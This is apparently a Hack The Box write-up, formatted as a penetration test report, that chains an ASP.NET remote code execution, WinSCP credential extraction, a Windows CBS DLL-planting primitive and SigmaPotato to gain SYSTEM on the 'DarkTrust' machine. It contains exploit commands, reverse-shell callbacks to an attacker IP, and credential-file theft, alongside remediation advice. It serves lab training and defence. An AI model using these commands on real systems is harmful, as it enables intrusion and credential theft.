---
title: "Security Assessment: DarkTrust (Hack The Box) — Penetration Testing Report"
published: true
description: "Comprehensive offensive security assessment and penetration testing report for DarkTrust (Hack The Box). Methodological analysis covering CVE-2026-142748 (ORPHEUS-IIS), WinSCP credential pivot, CVE-2026-88235 (DAEDALUS-CBS TrustFall), and SYSTEM escalation."
tags: cybersecurity, hackthebox, pentesting, infosec
series: "HackTheBox Enterprise Assessments"
cover_image: "https://raw.githubusercontent.com/araizcorp/araizcorp-writeups/main/hackthebox/darktrust/images/recon.png"
---

# Security Assessment Report: DarkTrust

![Hack The Box](https://img.shields.io/badge/Platform-Hack%20The%20Box-green.png?style=for-the-badge&logo=hackthebox) ![Difficulty](https://img.shields.io/badge/Difficulty-Medium-yellow.png?style=for-the-badge) ![OS](https://img.shields.io/badge/OS-Windows-blue.png?style=for-the-badge) ![Standards](https://img.shields.io/badge/Standards-PTES%20%2F%20NIST%20SP%20800--115-purple.png?style=for-the-badge) ![Assessor](https://img.shields.io/badge/Assessor-araizcorp%20Security%20Labs-blue.png?style=for-the-badge)

**Technical Security Assessment & Penetration Testing Report** conducted on the target environment **DarkTrust** hosted on **Hack The Box**, executed in accordance with **PTES (Penetration Testing Execution Standard)** and **NIST SP 800-115** methodologies.

> **Associated Exploit Research Repositories & Technical Deep Dives:**
> - **Initial Access PoC (`CVE-2026-142748`):** [GitHub: araizcorp/CVE-2026-142748-ORPHEUS-IIS](https://github.com/araizcorp/CVE-2026-142748-ORPHEUS-IIS) · [Dev.to Technical Article](https://dev.to/araizcorp/cve-2026-142748-nemesiis-unauthenticated-classic-aspnet-rce-on-iis-orpheus-iis-l3d)
> - **Local Privilege Primitive (`CVE-2026-88235`):** [GitHub: araizcorp/CVE-2026-88235-DAEDALUS-CBS](https://github.com/araizcorp/CVE-2026-88235-DAEDALUS-CBS) · [Dev.to Technical Article](https://dev.to/araizcorp/cve-2026-88235-trustfall-windows-cbs-trustedinstaller-primitive-daedalus-cbs-417e)

---

## 📑 1. Executive Summary

* **Assessment Objective:** Identify, validate, and remediate chained security vulnerabilities across the Windows Server target host to assess business impact on confidentiality, integrity, and availability.
* **Risk Rating:** `CRITICAL` (Unauthenticated remote code execution on IIS/ASP.NET chained with local credential recovery, an `INTERACTIVE` CBS TrustFall primitive, and `SYSTEM` token impersonation).
* **Initial Access Vector:** Unauthenticated classic ASP.NET / IIS code-generation vulnerability ([CVE-2026-142748 — NemesIIS](https://github.com/araizcorp/CVE-2026-142748-ORPHEUS-IIS)) validated with [`ORPHEUS-IIS`](https://github.com/araizcorp/CVE-2026-142748-ORPHEUS-IIS).
* **Lateral Pivot Vector:** Recoverable session credentials stored in `WinSCP.ini`, enabling RDP logon and acquisition of an `INTERACTIVE` token.
* **Privilege Escalation Vector:** Windows CBS External Transformer Executor ([CVE-2026-88235 — TrustFall](https://github.com/araizcorp/CVE-2026-88235-DAEDALUS-CBS)) via [`DAEDALUS-CBS`](https://github.com/araizcorp/CVE-2026-88235-DAEDALUS-CBS) staging a protected WBEM DLL, followed by `SeImpersonatePrivilege` escalation via SigmaPotato.
* **Engagement Outcome:** Complete Host Compromise (`User` and `SYSTEM` access verified; credentials and flag values sanitized).

### Target Technical Specifications

| Parameter | Technical Detail |
| :--- | :--- |
| **Target Host** | `DARKTRUST` |
| **Platform** | Hack The Box |
| **Operating System** | Microsoft Windows Server (IIS 10.0 / .NET Framework 4.8.1) |
| **Difficulty Rating** | Medium |
| **Associated CVE(s)** | [`CVE-2026-142748` (ORPHEUS-IIS)](https://github.com/araizcorp/CVE-2026-142748-ORPHEUS-IIS), [`CVE-2026-88235` (DAEDALUS-CBS)](https://github.com/araizcorp/CVE-2026-88235-DAEDALUS-CBS) |
| **Initial Foothold Vector** | Unauthenticated ASP.NET WinSxS carrier compilation (`DARKTRUST\svc_web`) |
| **Privilege Escalation Vector** | `INTERACTIVE` RDP token → `ICbsSession9` / `TiWorker.exe` protected write → `NETWORK SERVICE` → `SYSTEM` |
| **Lead Penetration Tester** | Pedro Araiz (`araizcorp`) |

---

## 🎯 2. Attack Path & Kill Chain Workflow

```
[ Phase 1: Reconnaissance & Service Enumeration ]
         │─── Full TCP scan identifies HTTPS (443/TCP) and RDP (3389/TCP)
         └─── Web stack fingerprinting confirms IIS 10.0 and ASP.NET 4.0.30319
         │
         ▼
[ Phase 2: Initial Foothold — CVE-2026-142748 (ORPHEUS-IIS) ]
         │─── WinSxS carrier discovery locates active .NET Framework 4.8.1 component
         └─── Compact asynchronous execution yields persistent PowerShell as DARKTRUST\svc_web
         │
         ▼
[ Phase 3: Credential Harvesting & Interactive Pivot ]
         │─── Local enumeration locates portable C:\Program Files\WinSCP\WinSCP.ini
         └─── Credential recovery grants RDP login with INTERACTIVE + REMOTE INTERACTIVE LOGON tokens
         │
         ▼
[ Phase 4: Privileged File Write — CVE-2026-88235 (DAEDALUS-CBS) ]
         │─── Non-destructive `daedalus_cbs.exe check` confirms ICbsSession9 access
         └─── `CopyData` manifest writes DLL into protected C:\Windows\System32\wbem\ via TiWorker.exe
         │
         ▼
[ Phase 5: Service Trigger & SYSTEM Escalation ]
         │─── `systeminfo` loads staged WBEM DLL, returning callback as NT AUTHORITY\NETWORK SERVICE
         └─── `SeImpersonatePrivilege` leveraged with SigmaPotato to obtain NT AUTHORITY\SYSTEM
```

---

## 🔬 3. Technical Walkthrough & Step-by-Step Proof of Concept

### Comprehensive Proof of Concept Execution Log

#### Step 01: Network Reconnaissance & Service Discovery
Executing a full TCP scan against the target host to enumerate open ports, service versions, and Windows host metadata.

```bash
nmap -sV -sC -p- <TARGET_IP> -Pn
```

![recon.png](https://raw.githubusercontent.com/araizcorp/araizcorp-writeups/main/hackthebox/darktrust/images/recon.png)

* **Assessment Finding:** Identified exposed HTTPS (`443/TCP`) and Microsoft Terminal Services / RDP (`3389/TCP`) on target `DARKTRUST`.

---

#### Step 02: IIS 10 & ASP.NET Stack Fingerprinting
Fingerprinting the HTTPS endpoint to confirm the web server and runtime version.

```bash
whatweb https://<TARGET_IP>
```

![stack.png](https://raw.githubusercontent.com/araizcorp/araizcorp-writeups/main/hackthebox/darktrust/images/stack.png)

* **Assessment Finding:** Confirmed **Microsoft IIS 10.0** serving **classic ASP.NET 4.0.30319**, making `CVE-2026-142748` applicable for assessment.

---

#### Step 03: WinSxS Carrier Discovery ([CVE-2026-142748](https://github.com/araizcorp/CVE-2026-142748-ORPHEUS-IIS))
Running [`orpheus_iis.py`](https://github.com/araizcorp/CVE-2026-142748-ORPHEUS-IIS/blob/main/orpheus_iis.py) to probe installed WinSxS ASP.NET components with compact marker payloads below the ~254-character URL segment limit.

```bash
./orpheus_iis.py -url https://<TARGET_IP> --insecure
```

![carrier.png](https://raw.githubusercontent.com/araizcorp/araizcorp-writeups/main/hackthebox/darktrust/images/carrier.png)

* **Assessment Finding:** Located the active `.NET Framework 4.8.1` carrier (`x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_f151494915932ca3/default.aspx`) returning the execution marker.

---

#### Step 04: Remote Command Execution via [ORPHEUS-IIS](https://github.com/araizcorp/CVE-2026-142748-ORPHEUS-IIS)
Validating unauthenticated remote command execution using the `X-C` header asynchronous execution stage ([CVE-2026-142748 PoC](https://github.com/araizcorp/CVE-2026-142748-ORPHEUS-IIS)).

```bash
./orpheus_iis.py -url https://<TARGET_IP> --insecure --cmd "whoami"
```

![orpheus.png](https://raw.githubusercontent.com/araizcorp/araizcorp-writeups/main/hackthebox/darktrust/images/orpheus.png)

* **Assessment Finding:** Command execution confirmed under the IIS application pool identity `DARKTRUST\svc_web`.

---

#### Step 05: Persistent PowerShell Reverse Channel
Establishing an in-memory PowerShell TCP callback to maintain process state during post-exploitation enumeration.

```bash
rlwrap nc -lvnp 4444
./orpheus_iis.py -url https://<TARGET_IP> --insecure --reverse <VPN_IP>:4444
```

![first-callback.png](https://raw.githubusercontent.com/araizcorp/araizcorp-writeups/main/hackthebox/darktrust/images/first-callback.png)

* **Assessment Finding:** Received a persistent interactive PowerShell session as `DARKTRUST\svc_web` and confirmed user-level access.

---

#### Step 06: Credential Enumeration via WinSCP Configuration
Enumerating installed applications and user profiles revealed `C:\Program Files\WinSCP\WinSCP.ini` containing a saved session with recoverable credential material.

```powershell
type 'C:\Program Files\WinSCP\WinSCP.ini'
```

![winscp-config.png](https://raw.githubusercontent.com/araizcorp/araizcorp-writeups/main/hackthebox/darktrust/images/winscp-config.png)

* **Assessment Finding:** Identified a saved WinSCP session profile for local account `sarah`, providing encrypted credential material for extraction in Step 07.

---

#### Step 07: WinSCP Credential Decryption via `WinSCPPasswdExtractor`
Extracting the stored session credentials from the recovered `WinSCP.ini` file using [`WinSCPPasswdExtractor`](https://github.com/NeffIsBack/WinSCPPasswdExtractor).

**Tool Installation:**
```bash
# Recommended via pipx
pipx install WinSCPPasswdExtractor

# Or via pip / manual script from GitHub
pip install WinSCPPasswdExtractor
# git clone https://github.com/NeffIsBack/WinSCPPasswdExtractor.git
```

**Credential Extraction:**
```bash
WinSCPPasswdExtractor --path ./WinSCP.ini
```

![winscp-extractor.jpg](https://raw.githubusercontent.com/araizcorp/araizcorp-writeups/main/hackthebox/darktrust/images/winscp-extractor.jpg)

* **Assessment Finding:** Successfully decrypted the saved `Sessions\sarah@dc.darktrust.htb` profile, revealing local user `sarah` and its password for lateral movement.

---

#### Step 08: RDP Logon & Interactive Token Verification
Validating the recovered credentials against RDP (`3389/TCP`) and inspecting the resulting session token.

```bash
nxc rdp <TARGET_IP> -u <RECOVERED_USER> -p '<REDACTED>'
xfreerdp /v:<TARGET_IP> /u:<RECOVERED_USER> /p:'<REDACTED>' /dynamic-resolution
```

![interactive-token.png](https://raw.githubusercontent.com/araizcorp/araizcorp-writeups/main/hackthebox/darktrust/images/interactive-token.png)

* **Assessment Finding:** Unlike the `svc_web` IIS service logon, the RDP desktop session carries both `INTERACTIVE` and `REMOTE INTERACTIVE LOGON` group SIDs, satisfying the COM activation precondition for `CVE-2026-88235`.

---

#### Step 09: Non-Destructive TrustFall Check ([CVE-2026-88235](https://github.com/araizcorp/CVE-2026-88235-DAEDALUS-CBS))
Transferring [`daedalus_cbs.exe`](https://github.com/araizcorp/CVE-2026-88235-DAEDALUS-CBS/tree/main/build) to the RDP session and running the non-destructive `check` mode to verify `ICbsSession9` and `CreateExternalTransformerExecutor` access ([DAEDALUS-CBS](https://github.com/araizcorp/CVE-2026-88235-DAEDALUS-CBS)).

```powershell
.\daedalus_cbs.exe check
```

![daedalus-check.png](https://raw.githubusercontent.com/araizcorp/araizcorp-writeups/main/hackthebox/darktrust/images/daedalus-check.png)

* **Assessment Finding:** Confirmed `INTERACTIVE` token membership and `HRESULT == 0` on `CoCreateInstance(ICbsSession9)`, `Initialize`, and `CreateExternalTransformerExecutor` without modifying the filesystem.

---

#### Step 10: Protected WBEM Staging via TiWorker (`CopyData` — [CVE-2026-88235](https://github.com/araizcorp/CVE-2026-88235-DAEDALUS-CBS))
Using [`daedalus_cbs.exe copy`](https://github.com/araizcorp/CVE-2026-88235-DAEDALUS-CBS) to construct an offline servicing `CopyData` manifest executed by `TiWorker.exe` (`TrustedInstaller`), placing a controlled DLL into the protected `C:\Windows\System32\wbem\` directory.

```powershell
.\daedalus_cbs.exe copy `
  --src C:\Users\Public\tzres.dll `
  --dst C:\Windows\System32\wbem\tzres.dll
```

![daedalus-copy.png](https://raw.githubusercontent.com/araizcorp/araizcorp-writeups/main/hackthebox/darktrust/images/daedalus-copy.png)

* **Assessment Finding:** All CBS servicing stages succeeded and `tzres.dll` was created inside `C:\Windows\System32\wbem\`, bypassing standard user ACL restrictions.

---

#### Step 11: Service Trigger & `NETWORK SERVICE` Callback
Executing `systeminfo` caused the WBEM service path to load the staged `tzres.dll`, returning a privileged service callback.

```powershell
systeminfo | Out-Null
```

![networkservice.png](https://raw.githubusercontent.com/araizcorp/araizcorp-writeups/main/hackthebox/darktrust/images/networkservice.png)

* **Assessment Finding:** Callback established as `NT AUTHORITY\NETWORK SERVICE` with `SeImpersonatePrivilege` enabled.

---

#### Step 12: SYSTEM Token Impersonation via SigmaPotato
Leveraging `SeImpersonatePrivilege` from the `NETWORK SERVICE` context to spawn a final `NT AUTHORITY\SYSTEM` PowerShell session.

```powershell
C:\Users\Public\SigmaPotato.exe --revshell <VPN_IP> <PORT>
```

![sigmapotato.png](https://raw.githubusercontent.com/araizcorp/araizcorp-writeups/main/hackthebox/darktrust/images/sigmapotato.png)

* **Assessment Finding:** Full `NT AUTHORITY\SYSTEM` compromise achieved and administrative proof verified (flag values omitted).

---

## 🛡️ 4. Strategic Remediation & Hardening Roadmap

### 🛡️ Prioritized Findings, Attack Path Preconditions & Repeatable Verification

| Finding & Precondition | Attack Path Impact | Remediation Action | Repeatable Verification Command |
| :--- | :--- | :--- | :--- |
| **P1: Classic ASP.NET Code-Generation RCE ([`CVE-2026-142748`](https://github.com/araizcorp/CVE-2026-142748-ORPHEUS-IIS))**<br>*Precondition:* Unpatched IIS 10 / ASP.NET 4.x exposing WinSxS endpoints and vulnerable URL path reduction. | **Critical (Initial Foothold)**<br>Allowed unauthenticated remote command execution as `DARKTRUST\svc_web`. | Apply Microsoft security updates, restrict legacy WebAdmin WinSxS paths, and block anomalous `U+2028` / cookieless paths at WAF/IIS. | `powershell -Command "Get-HotFix \| Sort-Object InstalledOn -Descending \| Select-Object -First 5"` |
| **P1: Windows CBS External Transformer Privilege Escalation ([`CVE-2026-88235`](https://github.com/araizcorp/CVE-2026-88235-DAEDALUS-CBS))**<br>*Precondition:* Any `INTERACTIVE` caller permitted to activate `ICbsSession9` and commit `CopyData` transforms via `TiWorker.exe`. | **Critical (Protected System Write)**<br>Allowed unprivileged RDP users to write binaries into `C:\Windows\System32\wbem\`. | Apply Microsoft TrustFall / CBS security patches and alert on non-admin `TiWorker.exe` writes to protected directories. | `.\daedalus_cbs.exe check` (Expected: `[NOT CONFIRMED]` / `E_ACCESSDENIED`) |
| **P2: Recoverable WinSCP Stored Credentials**<br>*Precondition:* Plaintext-recoverable session passwords stored in `C:\Program Files\WinSCP\WinSCP.ini`. | **High (Lateral Pivot)**<br>Bridged non-interactive `svc_web` service logon to an `INTERACTIVE` RDP session. | Remove static `WinSCP.ini` credentials, mandate WinSCP master password or key-based auth, and restrict RDP logon rights. | `Select-String -Path 'C:\Program Files\WinSCP\WinSCP.ini' -Pattern 'Password='` |

#### 🔬 Repeatable Verification Procedures (Defensive Validation)

**1. Verification for ASP.NET / IIS Mitigation (`CVE-2026-142748`):**
* **Validation Goal:** Confirm the WinSxS carrier probes no longer compile or execute injected code.
* **Deterministic Test Command:**
```bash
./orpheus_iis.py -url https://<TARGET_IP> --insecure --cmd "whoami" --debug
```
* **Expected Output upon Successful Remediation:**
```text
No vulnerable WinSxS carrier returned the execution marker (HTTP 400 / 403 / 404).
```

**2. Verification for Windows CBS / TrustFall Mitigation (`CVE-2026-88235`):**
* **Validation Goal:** Confirm an unprivileged `INTERACTIVE` user cannot obtain `CreateExternalTransformerExecutor`.
* **Deterministic Test Command:**
```powershell
.\daedalus_cbs.exe check
```
* **Expected Output upon Successful Remediation:**
```text
CreateExternalTransformerExecutor failed (Access Denied / non-zero HRESULT).
```

### Immediate Tactical Actions (P1)
1. **Patch ASP.NET & Windows CBS:** Deploy the latest Microsoft cumulative security updates covering `CVE-2026-142748` (NemesIIS) and `CVE-2026-88235` (TrustFall).
2. **Purge Stored Client Credentials:** Remove `C:\Program Files\WinSCP\WinSCP.ini` secrets and rotate the compromised RDP account password immediately.
3. **Restrict Interactive RDP Access:** Limit `Allow log on through Remote Desktop Services` to dedicated administrative jump hosts with MFA.

### Architectural & Defensive Hardening (P2)
1. **IIS Request Filtering & AppPool Isolation:** Enforce strict IIS Request Filtering rules, remove write permissions on unnecessary temp directories, and monitor `w3wp.exe` child process creation.
2. **File Integrity Monitoring (FIM) & EDR:** Alert on unauthorized DLL writes inside `C:\Windows\System32\wbem\` and unexpected `TiWorker.exe` file operations outside scheduled maintenance windows.
3. **Service Account Privilege Minimization:** Audit `SeImpersonatePrivilege` assignments across service identities to limit Potato-class escalation vectors.

---

## 📊 5. MITRE ATT&CK Enterprise Framework Mapping

| Tactic | Technique ID | Technique Name | Technical Application in Engagement |
| :--- | :--- | :--- | :--- |
| **Reconnaissance** | `T1595.002` | Active Scanning: Vulnerability Scanning | Full TCP port scan and IIS/ASP.NET stack fingerprinting |
| **Initial Access** | `T1190` | Exploit Public-Facing Application | Unauthenticated RCE via [`CVE-2026-142748`](https://github.com/araizcorp/CVE-2026-142748-ORPHEUS-IIS) (`ORPHEUS-IIS`) |
| **Execution** | `T1059.001` | Command and Scripting Interpreter: PowerShell | In-memory PowerShell reverse callback as `DARKTRUST\svc_web` |
| **Credential Access** | `T1552.001` | Unsecured Credentials: Credentials in Files | Extraction of stored session credentials from `WinSCP.ini` |
| **Lateral Movement** | `T1021.001` | Remote Services: Remote Desktop Protocol | RDP login establishing an `INTERACTIVE` desktop context |
| **Privilege Escalation** | `T1068` | Exploitation for Privilege Escalation | [`CVE-2026-88235`](https://github.com/araizcorp/CVE-2026-88235-DAEDALUS-CBS) (`DAEDALUS-CBS`) writing WBEM DLL via `TiWorker.exe` |
| **Privilege Escalation** | `T1134.001` | Access Token Manipulation: Token Impersonation | `SeImpersonatePrivilege` abuse via SigmaPotato to obtain `SYSTEM` |

---

© 2026 **araizcorp** — Technical documentation and security assessment portfolio developed for enterprise penetration testing enablement, vulnerability research, and defensive hardening.
